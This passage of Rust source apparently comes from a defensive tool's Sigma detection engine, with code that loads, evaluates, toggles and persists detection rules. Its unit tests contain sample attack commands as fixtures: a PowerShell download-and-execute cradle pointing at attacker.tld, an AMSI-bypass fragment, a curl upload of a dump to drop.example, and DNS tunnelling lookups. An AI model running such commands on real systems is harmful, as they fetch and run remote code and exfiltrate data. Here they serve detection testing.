                return u32::try_from(u).ok();
            }
            if let Some(s) = v.as_str() {
                if let Ok(parsed) = s.trim().parse::<u32>() {
                    return Some(parsed);
                }
            }
        }
    }
    None
}

// ============================================================================
// Thread-Safe LiveSigmaEngine
// ============================================================================

struct SigmaInner {
    rules_dir: Option<PathBuf>,
    rule_order: Vec<String>,
    rules: HashMap<String, CompiledSigmaRule>,
    custom_docs: HashMap<String, YamlValue>,
    total_evaluations: u64,
    total_hits: u64,
    seen_hits: HashSet<(String, String)>,
    seen_hits_order: VecDeque<(String, String)>,
    recent_hits: VecDeque<SigmaHit>,
}

impl SigmaInner {
    fn remember_hit(&mut self, rule_id: &str, event_key: &str) -> bool {
        let pair = (rule_id.to_string(), event_key.to_string());
        if self.seen_hits.contains(&pair) {
            return false;
        }
        if self.seen_hits_order.len() >= MAX_SEEN_HITS {
            if let Some(oldest) = self.seen_hits_order.pop_front() {
                self.seen_hits.remove(&oldest);
            }
        }
        self.seen_hits_order.push_back(pair.clone());
        self.seen_hits.insert(pair);
        true
    }

    fn insert_rule(&mut self, compiled: CompiledSigmaRule, is_custom: bool) {
        let id = compiled.id.clone();
        let raw_doc = compiled.raw_yaml.clone();
        if !self.rules.contains_key(&id) {
            self.rule_order.push(id.clone());
        }
        self.rules.insert(id.clone(), compiled);
        if is_custom {
            self.custom_docs.insert(id, raw_doc);
        }
    }
}

/// Thread-safe Live Community Sigma YAML detection engine.
pub struct LiveSigmaEngine {
    inner: Mutex<SigmaInner>,
}

impl LiveSigmaEngine {
    /// Load Sigma YAML rules from `rules_dir` if present, falling back to `DEFAULT_SIGMA_RULES`
    /// so all 20 bundled tracebox Sigma rules are always armed.
    pub fn new(rules_dir: Option<&Path>) -> Self {
        let mut inner = SigmaInner {
            rules_dir: rules_dir.map(|p| p.to_path_buf()),
            rule_order: Vec::new(),
            rules: HashMap::new(),
            custom_docs: HashMap::new(),
            total_evaluations: 0,
            total_hits: 0,
            seen_hits: HashSet::new(),
            seen_hits_order: VecDeque::with_capacity(1024),
            recent_hits: VecDeque::with_capacity(MAX_RECENT_HITS),
        };

        let mut loaded_from_dir = false;
        if let Some(dir) = rules_dir {
            if dir.is_dir() {
                if let Ok(rd) = fs::read_dir(dir) {
                    let mut yml_files: Vec<PathBuf> = rd
                        .filter_map(|e| e.ok().map(|ent| ent.path()))
                        .filter(|p| {
                            p.is_file()
                                && p.extension()
                                    .and_then(|e| e.to_str())
                                    .map(|e| {
                                        e.eq_ignore_ascii_case("yml")
                                            || e.eq_ignore_ascii_case("yaml")
                                    })
                                    .unwrap_or(false)
                        })
                        .collect();

                    yml_files.sort_by(|a, b| {
                        let a_core = a
                            .file_name()
                            .and_then(|n| n.to_str())
                            .map(|n| n.eq_ignore_ascii_case("tracebox_core_sigma.yml"))
                            .unwrap_or(false);
                        let b_core = b
                            .file_name()
                            .and_then(|n| n.to_str())
                            .map(|n| n.eq_ignore_ascii_case("tracebox_core_sigma.yml"))
                            .unwrap_or(false);
                        b_core.cmp(&a_core).then_with(|| a.cmp(b))
                    });

                    for path in yml_files {
                        let is_custom = path
                            .file_name()
                            .and_then(|n| n.to_str())
                            .map(|n| n.eq_ignore_ascii_case("custom_rules.yml"))
                            .unwrap_or(false);
                        if let Ok(raw_text) = fs::read_to_string(&path) {
                            for doc_de in YamlDeserializer::from_str(&raw_text) {
                                if let Ok(val) = YamlValue::deserialize(doc_de) {
                                    if val.is_null() {
                                        continue;
                                    }
                                    if let Ok(compiled) = compile_sigma_doc(&val) {
                                        inner.insert_rule(compiled, is_custom);
                                        loaded_from_dir = true;
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }

        if !loaded_from_dir {
            for doc_de in YamlDeserializer::from_str(DEFAULT_SIGMA_RULES) {
                if let Ok(val) = YamlValue::deserialize(doc_de) {
                    if val.is_null() {
                        continue;
                    }
                    if let Ok(compiled) = compile_sigma_doc(&val) {
                        inner.insert_rule(compiled, false);
                    }
                }
            }
        }

        Self {
            inner: Mutex::new(inner),
        }
    }

    /// Evaluate incoming normalized telemetry events against all enabled Sigma rules.
    pub fn evaluate_events(&self, events: &[JsonValue], source_type: &str) -> Vec<SigmaHit> {
        if events.is_empty() {
            return Vec::new();
        }

        let mut guard = match self.inner.lock() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };

        let enabled_ids: Vec<String> = guard
            .rule_order
            .iter()
            .filter(|id| guard.rules.get(*id).map(|r| r.enabled).unwrap_or(false))
            .cloned()
            .collect();

        if enabled_ids.is_empty() {
            return Vec::new();
        }

        let mut new_hits = Vec::new();

        for raw_event in events {
            let Some(obj) = raw_event.as_object() else {
                continue;
            };

            let (norm_event, full_text) = normalize_event_fields(obj, source_type);
            let ev_key = event_dedup_id(obj, source_type);
            guard.total_evaluations += 1;

            for rule_id in &enabled_ids {
                let matched = {
                    let Some(rule) = guard.rules.get(rule_id) else {
                        continue;
                    };
                    if !logsource_matches(rule, source_type, &norm_event) {
                        continue;
                    }
                    let sel_results: HashMap<String, bool> = rule
                        .selections
                        .iter()
                        .map(|(sname, sel)| (sname.clone(), sel.eval(&norm_event, &full_text)))
                        .collect();
                    rule.condition_ast.eval(&sel_results)
                };

                if !matched {
                    continue;
                }

                if !guard.remember_hit(rule_id, &ev_key) {
                    continue;
                }

                let (r_id, r_title, r_level, r_mitre) = {
                    let rule = guard.rules.get_mut(rule_id).unwrap();
                    rule.hits += 1;
                    (
                        rule.id.clone(),
                        rule.title.clone(),
                        rule.level.clone(),
                        rule.mitre.clone(),
                    )
                };
                guard.total_hits += 1;

                let proc_label = extract_basename(
                    norm_event
                        .get("image")
                        .or_else(|| norm_event.get("processname"))
                        .map(|s| s.as_str())
                        .unwrap_or(""),
                );

                let detail_piece = norm_event
                    .get("commandline")
                    .or_else(|| norm_event.get("objectname"))
                    .or_else(|| norm_event.get("targetfilename"))
                    .or_else(|| norm_event.get("queryname"))
                    .or_else(|| norm_event.get("message"))
                    .map(|s| s.as_str())
                    .unwrap_or(&proc_label);

                let mut summary = format!("[{}] {}", r_level.to_ascii_uppercase(), r_title);
                if !proc_label.is_empty() {
                    summary.push_str(&format!(" — {proc_label}"));
                }
                if !detail_piece.is_empty() && detail_piece != proc_label {
                    let snippet: String = detail_piece.chars().take(140).collect();
                    summary.push_str(&format!(": {snippet}"));
                }

                let hit_digest = &sha256_hex(&format!("{r_id}|{ev_key}"))[..12];
                let hit_id = format!("sig_{hit_digest}");
                let now = utc_now_iso();
                let ev_ts = {
                    let t = first_non_empty(obj, &["timestamp", "ts"]);
                    if t.is_empty() { now.clone() } else { t }
                };
                let pid = extract_u32_field(obj, &["pid", "ProcessId"]);
                let cmd_snip: String = norm_event
                    .get("commandline")
                    .map(|s| s.chars().take(240).collect())
                    .unwrap_or_default();

                let hit = SigmaHit {
                    id: hit_id.clone(),
                    hit_id,
                    rule_id: r_id,
                    rule_title: r_title,
                    level: r_level.clone(),
                    severity: level_to_severity(&r_level).to_string(),
                    mitre: r_mitre,
                    ts: now,
                    timestamp: ev_ts,
                    source_type: source_type.to_string(),
                    summary,
                    pid,
                    process_name: if proc_label.is_empty() {
                        None
                    } else {
                        Some(proc_label)
                    },
                    event_id: Some(ev_key.clone()),
                    details: serde_json::json!({
                        "image": norm_event.get("image").cloned().unwrap_or_default(),
                        "parent_image": norm_event.get("parentimage").cloned().unwrap_or_default(),
                        "command_line": cmd_snip,
                        "target_filename": norm_event.get("targetfilename").cloned().unwrap_or_default(),
                        "object_name": norm_event.get("objectname").cloned().unwrap_or_default(),
                        "query_name": norm_event.get("queryname").cloned().unwrap_or_default(),
                        "user": norm_event.get("user").cloned().unwrap_or_default(),
                        "windows_event_id": norm_event.get("eventid").cloned().unwrap_or_default(),
                    }),
                };

                if guard.recent_hits.len() >= MAX_RECENT_HITS {
                    guard.recent_hits.pop_back();
                }
                guard.recent_hits.push_front(hit.clone());
                new_hits.push(hit);
            }
        }

        new_hits
    }

    /// Compile, register, and optionally persist a custom Sigma YAML rule.
    pub fn add_rule_yaml(&self, yaml_content: &str) -> Result<SigmaRuleSummary, String> {
        let text = yaml_content.trim();
        if text.is_empty() {
            return Err("Sigma YAML content cannot be empty".to_string());
        }

        let mut docs = Vec::new();
        for doc_de in YamlDeserializer::from_str(text) {
            let val = YamlValue::deserialize(doc_de)
                .map_err(|e| format!("Invalid YAML syntax: {e}"))?;
            if !val.is_null() {
                docs.push(val);
            }
        }
        if docs.is_empty() {
            return Err("No Sigma rule document found in YAML payload".to_string());
        }

        let mut compiled_list = Vec::with_capacity(docs.len());
        for doc in &docs {
            compiled_list.push(compile_sigma_doc(doc)?);
        }

        let mut guard = self
            .inner
            .lock()
            .map_err(|_| "Sigma engine lock poisoned".to_string())?;

        let mut last_summary = None;
        for mut compiled in compiled_list {
            if let Some(prev) = guard.rules.get(&compiled.id) {
                compiled.hits = prev.hits;
            }
            let summary = compiled.to_summary();
            guard.insert_rule(compiled, true);
            last_summary = Some(summary);
        }

        // Persist custom rules to rules_dir/custom_rules.yml if rules_dir is configured
        if let Some(ref dir) = guard.rules_dir {
            let _ = fs::create_dir_all(dir);
            let custom_path = dir.join("custom_rules.yml");
            let mut serialized_docs = Vec::new();
            for val in guard.custom_docs.values() {
                if let Ok(s) = serde_yaml_ng::to_string(val) {
                    serialized_docs.push(s);
                }
            }
            if !serialized_docs.is_empty() {
                let _ = fs::write(custom_path, serialized_docs.join("---\n"));
            }
        }

        last_summary.ok_or_else(|| "Failed to add Sigma rule".to_string())
    }

    /// Enable or disable a loaded Sigma rule live by `rule_id`.
    pub fn toggle_rule(&self, rule_id: &str) -> Result<SigmaRuleSummary, String> {
        let mut guard = self
            .inner
            .lock()
            .map_err(|_| "Sigma engine lock poisoned".to_string())?;
        let rule = guard
            .rules
            .get_mut(rule_id)
            .ok_or_else(|| format!("Sigma rule not found: {rule_id}"))?;
        rule.enabled = !rule.enabled;
        Ok(rule.to_summary())
    }

    /// Return full Sigma engine status, rules list, and recent hits.
    pub fn status(&self) -> SigmaStatus {
        let Ok(guard) = self.inner.lock() else {
            return SigmaStatus::default();
        };
        let rules: Vec<SigmaRuleSummary> = guard
            .rule_order
            .iter()
            .filter_map(|id| guard.rules.get(id).map(|r| r.to_summary()))
            .collect();
        SigmaStatus {
            rules_loaded: rules.len(),
            total_evaluations: guard.total_evaluations,
            total_hits: guard.total_hits,
            rules,
            recent_hits: guard.recent_hits.iter().cloned().collect(),
        }
    }
}

// ============================================================================
// Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn loads_all_20_bundled_sigma_rules() {
        let engine = LiveSigmaEngine::new(None);
        let st = engine.status();
        assert_eq!(st.rules_loaded, 20, "expected all 20 bundled Sigma rules");
        assert_eq!(st.rules[0].id, "tracebox-sigma-001");
        assert_eq!(st.rules[19].id, "tracebox-sigma-020");
    }

    #[test]
    fn matches_authentic_events_across_categories_and_respects_not_filter() {
        let engine = LiveSigmaEngine::new(None);

        // 1. Browser spawning PowerShell (tracebox-sigma-001) + Encoded PowerShell (tracebox-sigma-003)
        let proc_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_browser_ps",
                "event_id": 1,
                "parent_image": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe -enc SQBFAFgA",
                "pid": 4100
            })],
            "sysmon",
        );
        let ids: Vec<&str> = proc_hits.iter().map(|h| h.rule_id.as_str()).collect();
        assert!(ids.contains(&"tracebox-sigma-001"), "expected tracebox-sigma-001, got {ids:?}");
        assert!(ids.contains(&"tracebox-sigma-003"), "expected tracebox-sigma-003, got {ids:?}");

        // 2. Download cradle with `not filter_tracebox` (tracebox-sigma-004)
        let filtered_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_tracebox_safe",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe Invoke-WebRequest https://example.com; Get-DnsClientCache"
            })],
            "sysmon",
        );
        assert!(
            !filtered_hits.iter().any(|h| h.rule_id == "tracebox-sigma-004"),
            "filter_tracebox must suppress tracebox-sigma-004"
        );

        let malicious_cradle = engine.evaluate_events(
            &[json!({
                "id": "ev_bad_cradle",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe IEX (New-Object Net.WebClient).DownloadString('https://attacker.tld/a.ps1')"
            })],
            "sysmon",
        );
        assert!(
            malicious_cradle.iter().any(|h| h.rule_id == "tracebox-sigma-004"),
            "expected tracebox-sigma-004 on download cradle"
        );

        // 3. Security SACL 4663 Canary access (tracebox-sigma-012)
        let sacl_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_sacl_4663",
                "event_id": 4663,
                "object_name": "C:\\Users\\V\\Documents\\Tracebox-Canary\\client_secrets.csv",
                "process_name": "C:\\Windows\\System32\\powershell.exe",
                "pid": 5200
            })],
            "security",
        );
        assert!(
            sacl_hits.iter().any(|h| h.rule_id == "tracebox-sigma-012"),
            "expected tracebox-sigma-012 on 4663 canary access"
        );

        // 4. High-entropy DNS regex + entropy (tracebox-sigma-016) & cloud exfil domain (tracebox-sigma-017)
        let dns_hits = engine.evaluate_events(
            &[
                json!({
                    "id": "ev_dns_tunnel",
                    "event_id": 22,
                    "query_name": "4f8a9c1e7b2d6f0a8e3c5b1d.exfil-c2.net",
                    "image": "C:\\Windows\\System32\\powershell.exe"
                }),
                json!({
                    "id": "ev_dns_mega",
                    "event_id": 22,
                    "query_name": "upload.mega.nz",
                    "image": "C:\\Tools\\rclone.exe"
                }),
            ],
            "sysmon",
        );
        let dns_ids: Vec<&str> = dns_hits.iter().map(|h| h.rule_id.as_str()).collect();
        assert!(dns_ids.contains(&"tracebox-sigma-016"), "expected tracebox-sigma-016, got {dns_ids:?}");
        assert!(dns_ids.contains(&"tracebox-sigma-017"), "expected tracebox-sigma-017, got {dns_ids:?}");

        // 5. PowerShell ScriptBlock AMSI bypass (tracebox-sigma-005)
        let ps_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_ps_amsi",
                "event_id": 4104,
                "ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
            })],
            "powershell",
        );
        assert!(
            ps_hits.iter().any(|h| h.rule_id == "tracebox-sigma-005"),
            "expected tracebox-sigma-005 on PowerShell AMSI ScriptBlock"
        );

        // 6. Deduplication: re-evaluating the exact same event must produce 0 new hits
        let dup_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_sacl_4663",
                "event_id": 4663,
                "object_name": "C:\\Users\\V\\Documents\\Tracebox-Canary\\client_secrets.csv"
            })],
            "security",
        );
        assert!(dup_hits.is_empty(), "duplicate (rule_id, event_id) must be deduplicated");
    }

    #[test]
    fn supports_live_add_rule_yaml_and_toggle_rule() {
        let tmp_dir = std::env::temp_dir().join(format!(
            "tracebox_sigma_test_{}",
            uuid::Uuid::new_v4()
        ));
        let engine = LiveSigmaEngine::new(Some(&tmp_dir));
        assert_eq!(engine.status().rules_loaded, 20);

        let custom_yaml = r#"
title: Custom Curl Exfil Probe
id: custom-curl-exfil-test
level: critical
tags:
  - attack.exfiltration
  - attack.t1041
logsource:
  category: process_creation
  product: windows
detection:
  selection_exe:
    Image|endswith: '\curl.exe'
  selection_args:
    CommandLine|contains|all:
      - '-T'
      - 'http'
  filter_localhost:
    CommandLine|contains: '127.0.0.1'
  condition: all of selection_* and not filter*
"#;

        let added = engine
            .add_rule_yaml(custom_yaml)
            .expect("custom Sigma YAML should compile");
        assert_eq!(added.id, "custom-curl-exfil-test");
        assert_eq!(added.mitre, vec!["T1041".to_string()]);
        assert_eq!(engine.status().rules_loaded, 21);

        let hits = engine.evaluate_events(
            &[json!({
                "id": "custom_ev_1",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\curl.exe",
                "command_line": "curl.exe -T C:\\Temp\\dump.zip https://drop.example/upload"
            })],
            "sysmon",
        );
        assert!(hits.iter().any(|h| h.rule_id == "custom-curl-exfil-test"));

        // Disable rule via toggle_rule and confirm it stops firing
        let toggled_off = engine
            .toggle_rule("custom-curl-exfil-test")
            .expect("toggle off");
        assert!(!toggled_off.enabled);

        let hits_while_off = engine.evaluate_events(
            &[json!({
                "id": "custom_ev_2",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\curl.exe",
                "command_line": "curl.exe -T C:\\Temp\\dump2.zip https://drop.example/upload"
            })],
            "sysmon",
        );
        assert!(
            !hits_while_off
                .iter()
                .any(|h| h.rule_id == "custom-curl-exfil-test"),
            "disabled rule must not fire"
        );

        let toggled_on = engine
            .toggle_rule("custom-curl-exfil-test")
            .expect("toggle on");
        assert!(toggled_on.enabled);

        let _ = fs::remove_dir_all(&tmp_dir);
    }
}
